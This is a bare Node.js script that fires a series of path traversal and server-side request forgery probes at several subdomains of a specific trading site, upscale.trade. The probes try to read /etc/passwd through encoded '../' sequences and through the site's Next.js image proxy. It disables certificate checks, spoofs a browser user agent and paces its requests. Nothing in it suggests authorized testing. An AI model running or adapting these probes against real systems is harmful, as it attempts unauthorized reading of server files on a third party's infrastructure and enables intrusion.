const https=require('https');
function req(host,path){return new Promise(r=>{
 const q=https.request({host,port:443,path,method:'GET',rejectUnauthorized:false,headers:{'user-agent':'Mozilla/5.0','accept':'*/*'}},res=>{
  let b='';res.on('data',d=>b+=d);res.on('end',()=>r({s:res.statusCode,l:b.length,ct:res.headers['content-type']||'',loc:res.headers.location||'',b:b.slice(0,120).replace(/[\r\n]+/g,' ')}));});
 q.on('error',e=>r({s:'ERR',b:String(e).slice(0,90)}));q.setTimeout(20000,()=>{q.destroy();r({s:'TIMEOUT',b:''})});q.end();});}
const C=encodeURIComponent; const opt=(u)=>'/_next/image;.png?url='+C(u)+'&w=64&q=75';
const tests=[
 ['upscale.trade',opt('https://static.upscale.trade/translate/..%2f..%2f..%2f..%2fetc%2fpasswd')],
 ['upscale.trade',opt('https://static.upscale.trade/translate/%2e%2e/%2e%2e/%2e%2e/etc/passwd')],
 ['upscale.trade',opt('https://app.upscale.trade/assets/..%2f..%2f..%2fetc%2fpasswd')],
 ['upscale.trade',opt('https://app.upscale.trade/api/certificates/3e1aea2d-1fe5-45db-9f23-c166a890f463/image?userDisplayName=x')],
 ['upscale.trade',opt('https://docs.upscale.trade/../../etc/passwd')],
 ['upscale.trade','/_next/image;.png?url=https%253A%252F%252Fstatic.upscale.trade%252Ftranslate%252F..%252F..%252F..%252Fetc%252Fpasswd&w=64&q=75'],
 ['static.upscale.trade','/translate/..%2f..%2f..%2f..%2fetc%2fpasswd'],
 ['static.upscale.trade','/translate/%2e%2e/%2e%2e/%2e%2e/etc/passwd'],
 ['static.upscale.trade','/translate/3f24887c60348750001d6c8d91c1d647/..%2f..%2f..%2f..%2fetc%2fpasswd'],
 ['feeds.upscale.trade','/../../etc/passwd'],
 ['feeds.upscale.trade','/_next/static/../../etc/passwd'],
 ['docs.upscale.trade','/llms.txt/../../etc/passwd'],
 ['docs.upscale.trade','/api/../../etc/passwd'],
 ['app.upscale.trade','/api/chart-storage/layouts/../../etc/passwd'],
 ['app.upscale.trade','/api/user/photo/../../etc/passwd'],
 ['app.upscale.trade','/api/positions/00000000-0000-0000-0000-000000000000/image?display=1&format=svg&variant=..%2f..%2fetc%2fpasswd']
];
(async()=>{for(const [h,p] of tests){const r=await req(h,p);console.log('Q',h,p.slice(0,110),'->',r.s,r.l,r.ct,'|',r.loc.slice(0,50),'|',r.b);await new Promise(x=>setTimeout(x,2600));}})();
